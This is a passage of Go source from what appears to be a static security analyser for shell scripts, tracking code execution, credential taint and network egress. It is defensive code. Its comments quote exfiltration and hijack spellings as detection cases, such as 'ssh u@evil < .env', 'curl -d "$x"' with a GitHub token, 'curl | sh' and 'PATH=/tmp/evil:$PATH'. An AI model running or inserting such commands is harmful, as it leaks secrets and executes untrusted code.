					// the literal spelling's.
					dyn.Name = name
					dyn.NameWord = &Word{Value: name, Literal: true}
				}
				it.elevateWrappers(dyn, effStart)
			}
			it.setStatus(name)
			it.stdout, it.stdoutKnown = "", false
			return
		}
	}

	// Payload executors that hand the invocation an inline command string —
	// ssh's remote COMMAND, `tsx --eval`, a git alias whose body runs shell
	// (`-c alias.x='!…'`), difftool/mergetool `--extcmd`, `npx -y <pkg>`,
	// `find -execdir` — execute code the report cannot bind. The knowledge
	// base declares their CodeExec channel, but a bounded CodeExec does not
	// carry the unresolvable execution the payload performs, so the invocation
	// degrades to a ⊤ verdict beside its own row's effects. The ⊤ uses the
	// conditional mode where the row's own targeted CodeExec is direct (an
	// alias body, an eval flag, -execdir), so the report fold keeps both the
	// targeted effect and the escalation (dx17/dx19); for ssh the modes are
	// the other way around (dx-A4).
	if inlinePayloadTop(name, argvW) {
		var e engine.Effect
		if commandBase(name) == "ssh" {
			e = it.markTopEffect("inline payload runs code the report cannot bind: assuming ⊤ (CodeExec)")
		} else {
			e = it.markTopConditionalEffect("inline payload runs code the report cannot bind: assuming ⊤ (CodeExec)")
		}
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(fromMvdanPos(c.Pos()), it.prog.File)})
	}

	// 4. Build the normalized invocation handed to the binding layer.
	pos := fromMvdanPos(c.Pos())
	var nameWord *Word
	if nameOK {
		nameWord = &Word{Value: name, Literal: true}
	} else if len(rest) > 0 {
		nameWord = &Word{Value: "", Literal: false}
	}
	var source string
	if it.prog != nil {
		source = it.prog.File
	}
	cmd := &Command{Pos: pos, Source: source, FailureBranch: it.failureBranch, Origin: it.payloadOrigin, Name: name, NameWord: nameWord, Wrappers: wrappers, Assigns: assigns, StdinTaint: it.stdinTaint, Redirs: it.cmdRedirs}
	argv := make([]string, 0, len(argvW))
	for _, a := range argvW {
		cmd.Args = append(cmd.Args, &Word{Value: a.val, Literal: a.lit, Taint: a.taint, Pos: a.pos, Dir: a.dir, Root: a.root, FromXargs: a.fromXargs, FromProcSubst: a.fromProcSubst})
		argv = append(argv, a.val)
	}
	it.addCmd(cmd)
	// A hook-bearing git subcommand whose repository is relocated (--git-dir,
	// -C, $GIT_DIR, or a `cd`) runs the hooks of that repository (Finding 69).
	it.gitHooksEffect(name, cmd)
	// sed's script operands may run commands (`e`, `s///e`): a non-literal one
	// is ⊤, a literal one's commands are analysed (Findings 102/132).
	var operandWords []*syntax.Word
	if len(rest) > 1 {
		operandWords = rest[1:]
	}
	it.sedScriptEffects(name, cmd, argv, operandWords)
	// Operands the knowledge base lowers as CodeExec over a command text are
	// analysed as the commands they are (Finding 132).
	it.commandOperandPayloads(name, cmd, argv)

	// Finding 2: a command-string wrapper carries its payload as a shell
	// command line rather than as argv words (`su -c CMD`, `script -c CMD`,
	// `flock -c CMD`), so the word peel cannot reach it. The string is analysed
	// here as the invocation it performs; it is handled before the no-command
	// fast path because the string *is* the wrapper's command — the wrapper does
	// not consume the line, it consumes the command.
	stringPayload := false
	if it.findDepth < maxFindDepth {
		it.findDepth++
		stringPayload = it.commandStringPayload(name, nameOK, argv, cmd)
		it.findDepth--
	}

	// 5. No command word.
	if len(rest) == 0 {
		if len(wrappers) > 0 && !stringPayload {
			// A bare `env` prints the process environment: a whole-environment
			// read (secret-bearing), not an unbounded execution.
			if bareEnvDump(wrappers) {
				e := engine.Effect{
					Kind:       engine.KindEnvRead,
					Target:     engine.ScopeBottom(),
					Mode:       engine.ModeDirect,
					Certainty:  engine.CertaintyCertain,
					Taint:      engine.TaintOf(engine.TaintSecret),
					Reversible: defaultReversible(engine.KindEnvRead),
				}
				it.effs = append(it.effs, e)
				it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: wrapperText(wrappers), Loc: sourceLoc(pos, it.prog.File)})
			} else {
				// The wrapper consumed its whole argument list (env -S '<cmd>',
				// sudo -i, timeout 5, bare xargs, …), leaving no effective
				// command. Degrade to ⊤ rather than fail open to an empty report.
				e := it.markTopEffect("wrapper consumed the whole command line")
				it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: wrapperText(wrappers), Loc: sourceLoc(pos, it.prog.File)})
			}
			// The elevation knowledge for privilege wrappers (sudo) lives in
			// the binding layer, so the wrapper-only call still goes through
			// the resolver seam (sudo -i runs a root shell even without an
			// inner command).
			it.elevateWrappers(cmd, effStart)
		}
		it.stdout, it.stdoutKnown = "", true
		return
	}

	// 6. Fold stdout, then dispatch. The effects this command contributed —
	// its own, plus those its argument expansions performed — also determine
	// the provenance of what it writes to stdout, which a following pipeline
	// stage reads as its stdin.
	if nameOK {
		it.stdout, it.stdoutKnown = it.stdoutOf(name, argv)
	} else {
		it.stdout, it.stdoutKnown = "", false
	}
	it.dispatch(name, nameOK, nameQuoted, argv, cmd, effStart)
	// A named environment read takes whatever provenance Σ holds for the
	// variable (Finding 77), and a split/csplit that handled credential
	// material marks the generated-name family it wrote (Finding 85).
	it.promoteEnvReadTaint(effStart)
	it.stageGeneratedPrefixes(name, nameOK, argv, effStart)
	it.stdoutTaint = it.outTaintOf(it.effs[effStart:], it.stdinTaint)
	// Finding 112: `history -r/-n FILE` (and `fc -R FILE`) load FILE into the
	// in-memory history, and a later `history`/`fc -l` prints those lines, so
	// the printing command's stdout carries the loaded file's provenance
	// exactly as if it had read the file itself.
	it.noteHistoryLoad(name, nameOK, argv, effStart)
	if nameOK && historyPrints(name, argv) {
		it.stdoutTaint = it.stdoutTaint.Join(it.state.HistoryTaint)
	}
	// A command's output can also be the data it was handed: `printf '%s' "$x"`
	// writes its argument, and that argument's provenance must reach the next
	// pipeline stage (Finding 63's `printf … | curl -d @-` spelling). Joining the
	// argument provenance is the same per-command over-approximation outTaintOf
	// already applies to what the command reads.
	it.stdoutTaint = it.stdoutTaint.Join(it.operandTaint(cmd))
	// A credential read performed by this statement makes its egress a carrier of
	// that data: the pairing is otherwise lost whenever the secret travels
	// through an intermediate whose provenance is not modelled (a dynamic
	// operand, an unmodelled assignment) — the same rule outTaintOf applies to
	// the command's own stdout (Findings 8/51/61/62/63/67). The statement's
	// operand provenance carries the second case: a value that came from a
	// credential-shaped environment variable (x=$GITHUB_TOKEN; curl -d "$x") is
	// secret even when no secret-read effect sits in this statement (Finding 7).
	it.taintEgressWithSecret(effStart, it.operandTaint(cmd))
}

// previewPrefixAssigns binds the assignments prefixing a command word (and the
// environment a wrapper donates) for the redirection walk that precedes the
// command, without emitting effects — execCall reports the EnvWrite effects.
// It returns the snapshots restoreVars needs afterwards.
func (it *interp) previewPrefixAssigns(cmd syntax.Command) []savedVar {
	call, ok := cmd.(*syntax.CallExpr)
	if !ok || len(call.Args) == 0 {
		return nil
	}
	var restore []savedVar
	for _, a := range call.Assigns {
		if a == nil || a.Name == nil || a.Value == nil {
			continue
		}
		val, known, taint := it.expandLiteral(a.Value)
		taint = taint.Join(it.envCredentialTaint(a.Value))
		name := a.Name.Value
		restore = append(restore, it.snapshotVar(name))
		it.bindAssignValue(name, a, val, known, taint)
	}
	_, wEnv, _, _ := it.norm.unwrap(call.Args)
	for _, we := range wEnv {
		if we.Value == nil {
			continue
		}
		restore = append(restore, it.snapshotVar(we.Name))
		if we.Value.Literal {
			it.state.SetKnown(we.Name, we.Value.Value, engine.TaintBottom())
		} else {
			it.state.SetUnknown(we.Name, we.Value.Taint)
		}
	}
	return restore
}

// savedVar is one variable as it stood before a command-prefix assignment
// rebound it (Finding 114): its name, its previous value (valid when had) and
// whether it was set at all.
type savedVar struct {
	name string
	prev Var
	had  bool
}

// snapshotVar records name's current state in Σ for a later restoreVars.
func (it *interp) snapshotVar(name string) savedVar {
	sv := savedVar{name: name}
	if v := it.state.Get(name); v != nil {
		sv.prev, sv.had = *v, true
	}
	return sv
}

// restoreVars puts every snapshotted variable back exactly as it stood: a
// variable the prefix assignment created is removed again (bash's `VAR=x cmd`
// leaves the shell's VAR untouched), a variable it rebound gets its previous
// value, taint and attributes back.
func (it *interp) restoreVars(sv []savedVar) {
	if len(sv) == 0 {
		return
	}
	for _, s := range sv {
		if !s.had {
			delete(it.state.Vars, s.name)
			continue
		}
		v := it.state.Vars[s.name]
		if v == nil {
			v = &Var{}
			it.state.Vars[s.name] = v
		}
		*v = s.prev
	}
}

// assignTarget resolves a nameref chain to the variable an assignment really
// writes: `declare -n ref=X; ref=$(…)` assigns X (Finding 88). The walk is
// bounded so a cyclic nameref cannot spin.
func (it *interp) assignTarget(name string) string {
	for i := 0; i < 8; i++ {
		v := it.state.Get(name)
		if v == nil || v.Ref == "" || v.Ref == name {
			return name
		}
		name = v.Ref
	}
	return name
}

// bindAssignValue applies an assignment's value to Σ: the array/index forms are
// unknown, `+=` appends to the existing value, a known value is stored, and
// an integer-attributed variable turns the assignment into unevaluated
// arithmetic. The target is the nameref's pointee when the name is a nameref.
func (it *interp) bindAssignValue(name string, a *syntax.Assign, val string, known bool, taint engine.Taint) {
	name = it.assignTarget(name)
	assumed := it.wordAssumed(a.Value)
	switch {
	case a.Array != nil || a.Index != nil:
		it.state.SetUnknown(name, taint)
	case a.Append:
		// name+=value appends to the existing value: the previous provenance
		// is part of the result whether or not the previous text is known
		// (Finding 88: `S+=x` on an unknown-but-secret S kept only x's ⊥).
		prev := it.state.Get(name)
		if prev != nil && prev.Set {
			taint = taint.Join(prev.Taint)
		}
		if prev != nil && prev.Set && prev.Known {
			assumed = assumed || prev.Assumed
			it.state.SetKnown(name, prev.Value+val, taint)
		} else if prev != nil && prev.Set {
			it.state.SetUnknown(name, taint)
		} else {
			it.state.SetKnown(name, val, taint)
		}
	case known:
		if prev := it.state.Get(name); prev != nil && prev.Int {
			// `declare -i x; x=1+1` — the assignment is arithmetic.
			it.state.SetUnknown(name, taint)
		} else {
			it.state.SetKnown(name, val, taint)
		}
	default:
		it.state.SetUnknown(name, taint)
	}
	it.state.markAssumed(name, assumed)
}

// taintEgressWithSecret joins the secret label onto a statement's bottom-tainted
// egress when the same statement read credential material — either through a
// secret-read effect of its own or through a secret-tainted operand. It only ever
// adds a label to a sink that carries none, so a sink whose provenance is already
// known is untouched and an ordinary upload (no secret in the statement) is
// unaffected.
func (it *interp) taintEgressWithSecret(effStart int, payload engine.Taint) {
	if effStart < 0 || effStart >= len(it.effs) {
		return
	}
	secret := payload.Contains(engine.TaintSecret)
	if !secret {
		for _, e := range it.effs[effStart:] {
			if engine.IsSecretRead(e) {
				secret = true
				break
			}
		}
	}
	if !secret {
		return
	}
	for i := effStart; i < len(it.effs); i++ {
		if it.effs[i].Kind == engine.KindNetEgress && it.effs[i].Taint.IsBottom() {
			it.effs[i].Taint = it.effs[i].Taint.Join(engine.TaintOf(engine.TaintSecret))
		}
	}
}

// elevateWrappers consults the resolver for a call that never reaches the
// ordinary binding path — the wrapper consumed the whole command line, or the
// inner command's name is not statically known, or the inner call is a
// code-execution sink or code-executing builtin (those branches return before
// the ordinary resolver consult). The elevation knowledge for privilege
// wrappers (sudo) lives in the binding layer, so the call still goes through
// the seam: the binder reports the wrapper's own effects (PrivEsc for sudo,
// per the refined -u doctrine) and, for a dynamically-named inner command, its
// own ⊤ on top. A ⊤ CodeExec the interpreter has already derived FOR THE SAME
// STATEMENT (the effects from effStart on) subsumes the binder's own ⊤ —
// Report.Normalize keys the merge on the flow role, so adding both would
// report the same unknown execution twice. Callers must have derived their own
// interpreter-side ⊤ first, which is what makes the subsumption sound; the
// statement boundary keeps an earlier statement's ⊤ from suppressing this
// statement's binder evidence. A nil resolver contributes nothing.
func (it *interp) elevateWrappers(cmd *Command, effStart int) {
	if it.res == nil || len(cmd.Wrappers) == 0 {
		return
	}
	bound := it.res(cmd, it.resolutionProgram())
	// The seam is consulted here for the wrapper's own elevation evidence.
	// A result without a PrivEsc effect has nothing this path needs: in
	// particular its unresolved-inner ⊤ (the interpreter deliberately skips
	// shell-only builtins and code-execution names) must not fabricate a
	// Critical verdict for benign `env true`-style lines — such a line runs
	// effect-free, and the elevation knowledge is exactly what is absent.
	hasElevation := false
	for _, e := range bound.Effects {
		if e.Kind == engine.KindPrivEsc {
			hasElevation = true
			break
		}
	}
	if !hasElevation {
		return
	}
	if hasTopCodeExec(it.effs[effStart:]) {
		bound.Effects = dropTopCodeExec(bound.Effects)
		bound.Derivations = dropTopCodeExecDerivations(bound.Derivations)
	}
	it.effs = append(it.effs, bound.Effects...)
	it.ders = append(it.ders, bound.Derivations...)
}

// hasTopCodeExec reports whether the given statement-scoped effect slice
// already records a ⊤ CodeExec effect, under any network-flow role.
func hasTopCodeExec(effs []engine.Effect) bool {
	for _, e := range effs {
		if e.Kind == engine.KindCodeExec && e.Target.IsTop() {
			return true
		}
	}
	return false
}

// dropTopCodeExec removes the ⊤ CodeExec effects from a binder result, keeping
// the rest in order. The copies are fresh slices: the seam contract makes the
// result owned by the caller, and a non-mutating filter keeps that true even
// if a resolver ever returns shared backing arrays.
func dropTopCodeExec(effs []engine.Effect) []engine.Effect {
	kept := make([]engine.Effect, 0, len(effs))
	for _, e := range effs {
		if e.Kind == engine.KindCodeExec && e.Target.IsTop() {
			continue
		}
		kept = append(kept, e)
	}
	return kept
}

// dropTopCodeExecDerivations removes the derivations that justify the ⊤
// CodeExec effects dropTopCodeExec removed, so no why-trace is left pointing
// at a dropped effect.
func dropTopCodeExecDerivations(ders []engine.Derivation) []engine.Derivation {
	kept := make([]engine.Derivation, 0, len(ders))
	for _, d := range ders {
		if d.Effect.Kind == engine.KindCodeExec && d.Effect.Target.IsTop() {
			continue
		}
		kept = append(kept, d)
	}
	return kept
}

// dispatch applies the name-resolution chain with the interpreter's own state:
// aliases are expanded, functions are executed, code-execution sinks and
// code-executing builtins yield ⊤, and every other command's effects come from
// the resolver.
func (it *interp) dispatch(name string, nameOK, nameQuoted bool, argv []string, cmd *Command, effStart int) []engine.Effect {
	if !nameOK {
		e := it.markTopEffectFlow("dynamically-named command", it.sinkFlowRole(cmd))
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: cmd.Name, Loc: sourceLoc(cmd.Pos, it.prog.File)})
		// A privilege wrapper over a dynamically-named command (sudo "$X")
		// still elevates: consult the resolver seam for the wrapper's own
		// effects even though the inner name cannot be bound.
		it.elevateWrappers(cmd, effStart)
		it.statusKnown = false
		return nil
	}

	// An external-exec wrapper (command/env/sudo/nohup/timeout/xargs/setsid)
	// looks the operand up in PATH and execs it in a new process, so shell
	// aliases and functions are bypassed; `command` additionally suppresses
	// alias expansion.
	external := len(cmd.Wrappers) > 0

	// alias expansion (bounded, then handed to the interpreter proper). bash
	// expands an alias only for an unquoted command word, so a quoted or
	// backslash-escaped name is never rewritten to the alias body (Finding 78);
	// and when an earlier `alias`/`unalias` operand was not statically known the
	// table itself is unbounded, so the invocation degrades to ⊤ instead of
	// trusting a body that may no longer be declared.
	if !external && !nameQuoted && it.state.ExpandAliases {
		for depth := 0; depth < maxAliasDepth; depth++ {
			body, ok := it.state.Aliases[name]
			if !ok {
				break
			}
			if it.aliasOpaque {
				e := it.markTopEffectFlow("alias table not statically known", it.sinkFlowRole(cmd))
				it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(cmd.Pos, it.prog.File)})
				it.setStatus(name)
				return nil
			}
			nn, nargs, rewritten, ok2 := it.expandAliasInvocation(body, cmd, argv)
			if !ok2 {
				break
			}
			name, argv = nn, nargs
			if rewritten != nil {
				// The body carried a wrapper chain, environment assignments or
				// an expansion-bearing word: it was expanded against Σ and
				// handed over as a whole invocation, so the binder sees the
				// payload the alias really runs (Findings 19/20).
				cmd = rewritten
				nameOK = rewritten.Name != ""
				argv = make([]string, 0, len(rewritten.Args))
				for _, w := range rewritten.Args {
					argv = append(argv, w.Value)
				}
			}
			// A wrapper donated by the body makes the effective command
			// external: bash execs it in a new process, so no further alias
			// applies to it.
			if len(cmd.Wrappers) > 0 {
				break
			}
		}
	}

	// find(1)'s -exec/-execdir/-ok/-okdir actions run an arbitrary command on
	// every file the search matched: analyse each payload as the invocation it
	// performs (Finding 2). It is handled here, after alias expansion, so the
	// alias spelling of the same invocation (`alias p='find … -exec …'; p`)
	// reports what the direct spelling reports. A payload the analysis cannot
	// bound — a dynamically-named command, an expansion-bearing word, an
	// unresolvable search root — degrades to ⊤, never to a narrow, fabricated
	// effect set.
	if nameOK && name == "find" && cmd != nil && it.findDepth < maxFindDepth {
		it.findDepth++
		for _, pl := range it.norm.findPayloadsOfWords(cmd.Args) {
			if pl == nil || pl.Cmd == nil {
				continue
			}
			if !pl.Certain || pl.Cmd.Name == "" {
				e := it.markTopEffect("find exec payload not analyzable")
				it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: "find", Loc: sourceLoc(cmd.Pos, it.prog.File)})
				continue
			}
			anchorCommand(pl.Cmd, cmd.Pos)
			pArgs := make([]string, 0, len(pl.Cmd.Args))
			for _, w := range pl.Cmd.Args {
				pArgs = append(pArgs, w.Value)
			}
			it.dispatch(pl.Cmd.Name, true, false, pArgs, pl.Cmd, len(it.effs))
		}
		it.findDepth--
		// find's own output is the list of matched paths: with one literal root
		// and one literal -name/-iname pattern every match is root/pattern, so
		// a following `| xargs cat` resolves its items to that file (Finding
		// 84) instead of reading nothing.
		if out, ok := findStdout(cmd.Args); ok {
			it.stdout, it.stdoutKnown = out, true
		}
	}

	// shell functions declared by the program — but only definitions that have
	// actually executed. `state.Funcs` is the executable table `execFuncDecl`
	// fills in execution order; `funcRaw` holds every body in the file and is
	// only the storage a call reads. Resolving straight from funcRaw let a dead
	// definition (`if false; then curl() { :; }; fi`, a subshell, a definition
	// after the call, or one removed by `unset -f`) shadow the real command
	// (Finding 4).
	if fn := it.state.Funcs[name]; fn != nil && !external {
		if fd := it.funcRaw[name]; fd != nil {
			it.callFunc(fd, argv, cmd)
			// A user function's exit status is the body's last status; keying it
			// on the (possibly builtin-matching) name would be wrong, so leave
			// whatever the body computed (unknown for a body that computes none).
			return nil
		}
	}

	// Implicit-shell wrappers: with no command of their own and standard input
	// fed by a pipe/heredoc/redirect, they start a shell that reads the commands
	// from stdin (`echo '…' | sudo su -`, `… | script -q /dev/null`,
	// `… | chroot /mnt`, `… | newgrp docker`, `… | switch_root /mnt /bin/sh`).
	// That is code execution the analysis cannot bound, so it degrades to ⊤
	// (Finding 9); the wrapper's own PrivEsc/FSWrite row still binds below.
	if it.stdinFed && implicitShellStdin(wrapperName(name), argv) {
		e := it.markTopEffectFlow("wrapper runs a shell reading standard input", it.sinkFlowRole(cmd))
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(cmd.Pos, it.prog.File)})
		it.setStatus(name)
		return nil
	}

	// code-execution sinks: data flowing in is data executed. The invoked
	// program is resolved to the sink it runs — by basename (`/bin/sh`) and
	// through `env` (`/usr/bin/env bash`) — so a path-qualified invocation is
	// recognised like the bare spelling.
	//
	// Exception: a sink that is ALSO a package manager spells its bounded
	// dependency subcommands with the same binary (`bun add …`,
	// `python -m pip install …`). Those invocations do not execute the
	// program text the analysis cannot see — the knowledge-base row models the
	// store/registry effects — so they fall through to the declared-effects
	// binding below instead of degrading to ⊤. Every other spelling of the
	// same binary (bun run/create, python script/-c) keeps the ⊤.
	// Direct Bun invocations carry contextual effects through the resolver.
	// Keep the interpreter sink for stdin flows and opaque dispatch.
	//
	// The whole composition — sink resolution, the Bun CLI exception, the
	// package-manager forms and their startup conditions, env peeling — is
	// SinkGate, the one shared predicate: the JavaScript Bun.spawn binding
	// consults the same gate (with its own SinkGateState facts), so the two
	// dispatch paths cannot drift apart.
	if SinkGate(name, argv, it) {
		// The shell's command-hash state can shadow the sink name itself: after
		// `PATH=/tmp/evil:$PATH` (hashOpaque) or `hash -p /tmp/evil sh` (an
		// untrusted binding), `sh` is not the system shell whose `-c` payload or
		// stdin body the walk below assumes. The resolution guard therefore runs
		// BEFORE any payload walk, so a rebound sink degrades to ⊤ instead of
		// having its payload analysed as the system interpreter.
		var top bool
		if name, cmd, top = it.sinkResolutionTop(name, argv, cmd, effStart); top {
			return nil
		}
		sink := sinkName(name, argv)
		// Statically-known stdin delivered to a shell sink — a heredoc body
		// (`sh <<EOF … EOF`, roadmap T0.4) or an echo/printf pipe — is code
		// the analysis CAN bound: walk it so its effects surface beside the
		// sink's ⊤. Only when the invocation actually reads its program from
		// stdin, though: `printf x | bash -c cat` feeds `cat` data, never
		// code, and walking the bytes would fabricate the phantom program's
		// effects on a report that must stay precise about its concrete
		// facts. A non-shell interpreter (`python3 -`) reads its program from
		// stdin too, but that program is not shell source — stdinIsProgram
		// keeps the walk off those spellings, and the sink's ⊤ covers the
		// bytes. Unknown stdin (curl | sh) never reaches this walk and stays
		// the download cradle.
		sinkArgv := argv
		if commandBase(name) == "env" {
			// The path-qualified `env` spelling's argv still carries env's
			// own options, assignments and the interpreter operand; without
			// peeling them the predicate would read the interpreter as a
			// script operand and over-skip `env bash <<EOF`.
			sinkArgv = interpreterArgs(argv)
		}
		// An xargs-delivered payload never reads its program from stdin: real
		// xargs places the input items on the payload operands, never as the
		// program text, so walking them as a program fabricated the phantom
		// program effects for a command that executes nothing (real sh opens
		// a script literally named by the first item). The sink top covers
		// the items either way.
		if stdinIsProgram(sink, sinkArgv) && !hasXargsWrapper(cmd.Wrappers) {
			it.execKnownStdinBody(cmd)
		}
		// A shell invoked with `-c CMD` runs CMD as a shell program: the
		// command string is analysed as the program it is (bounded by the
		// payload-nesting limit) instead of degrading the whole invocation to
		// ⊤. Only a direct shell spelling is walked — `env bash -c …` still
		// takes the sink's ⊤ — and an unknown or unparsable payload keeps the
		// ⊤ below (no-silent-miss).
		if commandBase(name) == sink {
			if text, literal, present := shellCommandString(sink, argv, cmd.Args); present && literal && it.execShellCommandString(text, cmd) {
				it.elevateWrappers(cmd, effStart)
				it.setStatus(name)
				return nil
			}
		}
		e := it.markTopEffectFlow("code-execution sink "+strconv.Quote(sink), it.sinkFlowRole(cmd))
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: sink, Loc: sourceLoc(cmd.Pos, it.prog.File)})
		// A privilege wrapper over a sink (`sudo sh -c …`) still elevates:
		// consult the resolver seam for the wrapper's own effects even though
		// the sink branch never reaches the ordinary binding flow.
		it.elevateWrappers(cmd, effStart)
		it.setStatus(name)
		return nil
	}

	// A command language delivered on standard input is code the analysis cannot
	// bound: sqlite3's `.shell`, gdb's `shell`, an interactive SQL client's
	// `\!`, ssh's remote login shell. The operand spellings of the same
	// capability are declared CodeExec in the knowledge base, so the stdin
	// spelling must reach the same ⊤ verdict instead of binding only the
	// program's file operands (Finding 60).
	if it.stdinFed && stdinCodeClient(name, argv) {
		e := it.markTopEffectFlow("command language on standard input to "+strconv.Quote(commandBase(name)), it.sinkFlowRole(cmd))
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: commandBase(name), Loc: sourceLoc(cmd.Pos, it.prog.File)})
		it.elevateWrappers(cmd, effStart)
		it.setStatus(name)
		// A client whose own row declares an effect the stdin bytes leave
		// through keeps binding beside the ⊤: the deferred-execution clients
		// (at/batch/crontab) declare the Persist effect of scheduling the
		// commands (Findings 8/53), and ssh declares the destination its
		// standard input is forwarded to (the HOST positional's NetEgress), so
		// `ssh u@evil < .env` still reports the channel the secret leaves by.
		if !stdinClientKeepsRow(commandBase(name)) && !deferredExecutionClient(commandBase(name)) {
			return nil
		}
	}

	// builtins that mutate Σ
	it.builtinState(name, argv, cmd)
	// `fc` without -l opens an editor ($FCEDIT, $EDITOR, emacs) on the selected
	// history commands and re-executes them: the editor and the replayed
	// commands are code the invocation does not show, so the form degrades to
	// ⊤ (Finding 75). The binding flow still runs, so the knowledge-base row's
	// own effects stay in the report beside it.
	if name == "fc" && !fcListsHistory(argv) && !fcNamesEditor(argv) {
		e := it.markTopEffect("fc opens an editor and re-executes history commands")
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(cmd.Pos, it.prog.File)})
	}
	// value-assigning builtins whose target variable the state emitter above does
	// not model (mapfile/readarray, printf -v): a credential read into the
	// variable must keep its provenance, or the sink that uploads it is
	// untainted (Finding 51).
	it.assigningBuiltinState(name, argv, cmd)
	// `set --` / `shift` rebind the positional parameters (Finding 61)
	it.positionalState(name, argv, cmd)

	// name-resolution state: `unalias -a` clears the alias table and
	// `hash -p` installs a command-hash binding, so both change what a LATER
	// command word runs. They are applied here, outside the variable transfer
	// function, because their subject is the resolution table and not Σ
	// (Findings 76/78).
	it.resolutionState(name, argv)

	// builtins that execute code supplied at run time. `trap` executes its
	// ACTION only when one is registered; the bare listing/query forms
	// (`trap`, `trap -p`, `trap - SIG`) carry no action and execute nothing.
	// An ACTION the analysis could not resolve (`trap "$A" EXIT` with $A read
	// from a file) expands to an empty word but is an action all the same, so
	// the word's literalness — not only its expanded text — decides (Finding
	// 93).
	if isCodeExecBuiltin(name) && (name != "trap" || trapRegistersAction(argv, cmd.Args)) {
		e := it.markTopEffectFlow("code-executing builtin "+strconv.Quote(name), it.sinkFlowRole(cmd))
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(cmd.Pos, it.prog.File)})
		// A privilege wrapper over a code-executing builtin (`sudo eval …`)
		// still elevates: consult the resolver seam for the wrapper's own
		// effects even though this branch never reaches the ordinary binding
		// flow.
		it.elevateWrappers(cmd, effStart)
		it.setStatus(name)
		return nil
	}

	// builtins that are pure shell state: they have no external effect, so
	// asking the knowledge base about them would only produce a spurious ⊤,
	// and no elevation is claimed for them either (`sudo true` reports a
	// benign empty report — a documented precision residual, SECURITY.md
	// Known Risks).
	if isShellOnlyBuiltin(name) {
		switch name {
		case "break":
			it.ctl = ctlBreak
		case "continue":
			it.ctl = ctlContinue
		case "return":
			it.ctl = ctlReturn
		case "exit":
			it.ctl = ctlExit
		}
		it.setStatus(name)
		return nil
	}

	// declared effects, from the binding layer
	if it.res == nil {
		it.addNote("no effect resolver bound for " + strconv.Quote(name))
		it.setStatus(name)
		return nil
	}
	// The shell's command-hash table: bash resolves a name bound by
	// `hash -p PATH NAME` to PATH without consulting PATH or a builtin of the
	// same name, so the invocation runs that binary's effects — not the
	// knowledge-base row of the name (Finding 76). A binding whose path (or
	// whose name) the analysis could not resolve leaves the invocation
	// unbounded, so it degrades to ⊤ instead of asserting a narrow effect set.
	// The check is deliberately not restricted to unwrapped calls: `command`
	// still resolves the inner name through the shell's command lookup, and a
	// hash-table spelling of PATH rebinding must not escape the ⊤ merely
	// because the call is wrapped (Finding 51a). A path in one of the fixed
	// system directories (the same set `pathRebinds` trusts) names the binary
	// its basename is documented as, so the invocation is rebound to it.
	if it.hashOpaque && !isShellBuiltinName(name) {
		why := it.hashOpaqueWhy
		if why == "" {
			why = "name resolution unbound after a dynamic hash -p"
		}
		e := it.markTopEffectFlow(why, it.sinkFlowRole(cmd))
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(cmd.Pos, it.prog.File)})
		it.elevateWrappers(cmd, effStart)
		it.setStatus(name)
		return nil
	}
	if hashed, ok := it.hashTable[name]; ok && !isShellBuiltinName(name) {
		base, trusted := trustedHashPath(hashed)
		if !trusted {
			// A hashed name runs the bound binary, not the knowledge-base row of
			// the name. The bound path is outside the name → binary mapping the
			// model documents, so its effects are unknown: degrade to ⊤ rather
			// than rebind the basename to the modelled row (Finding 51).
			e := it.markTopEffectFlow("hashed name "+strconv.Quote(name)+" is bound to "+strconv.Quote(hashed), it.sinkFlowRole(cmd))
			it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(cmd.Pos, it.prog.File)})
			it.elevateWrappers(cmd, effStart)
			it.setStatus(name)
			return nil
		}
		// The bound path lies in a fixed system directory, so its basename
		// names the binary the knowledge base documents: run that binary's
		// effects (Finding 51). The copy keeps the wrappers, so `command cat`
		// after `hash -p /usr/bin/rm cat` binds `command rm …`.
		rebound := *cmd
		rebound.Name = base
		cmd = &rebound
		name = base
	}
	// A quoted or backslash-escaped command word is never alias-expanded, so
	// the resolution view must not carry the alias the shell would ignore.
	rp := it.resolutionProgram()
	if nameQuoted {
		rp = it.resolutionProgramExcluding(name)
	}
	bound := it.res(cmd, rp)
	it.effs = append(it.effs, bound.Effects...)
	it.ders = append(it.ders, bound.Derivations...)
	it.setStatus(name)
	return bound.Effects
}

// sinkResolutionTop applies the shell's command-hash resolution guards to a
// code-execution sink before any payload walk. A rebind through an untrusted
// `hash -p` or an opaque resolution table (`PATH=/tmp/evil:$PATH`, a dynamic
// hash operand, a `BASH_CMDS` write) means the name is not the system
// interpreter the walk assumes, so the sink degrades to ⊤ and the caller must
// not walk its payload. A trusted system-directory binding is followed to its
// basename; the returned name/cmd are the rebound invocation. The boolean
// reports that the caller must stop (the ⊤ effect was already emitted).
func (it *interp) sinkResolutionTop(name string, argv []string, cmd *Command, effStart int) (string, *Command, bool) {
	if isShellBuiltinName(name) {
		return name, cmd, false
	}
	if it.hashOpaque {
		why := it.hashOpaqueWhy
		if why == "" {
			why = "name resolution unbound after a dynamic hash -p"
		}
		e := it.markTopEffectFlow(why, it.sinkFlowRole(cmd))
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(cmd.Pos, it.prog.File)})
		it.elevateWrappers(cmd, effStart)
		it.setStatus(name)
		return name, cmd, true
	}
	hashed, ok := it.hashTable[name]
	if !ok {
		return name, cmd, false
	}
	base, trusted := trustedHashPath(hashed)
	if !trusted {
		e := it.markTopEffectFlow("hashed name "+strconv.Quote(name)+" is bound to "+strconv.Quote(hashed), it.sinkFlowRole(cmd))
		it.derive(e, engine.Atom{Kind: engine.AtomCommand, Text: name, Loc: sourceLoc(cmd.Pos, it.prog.File)})
		it.elevateWrappers(cmd, effStart)
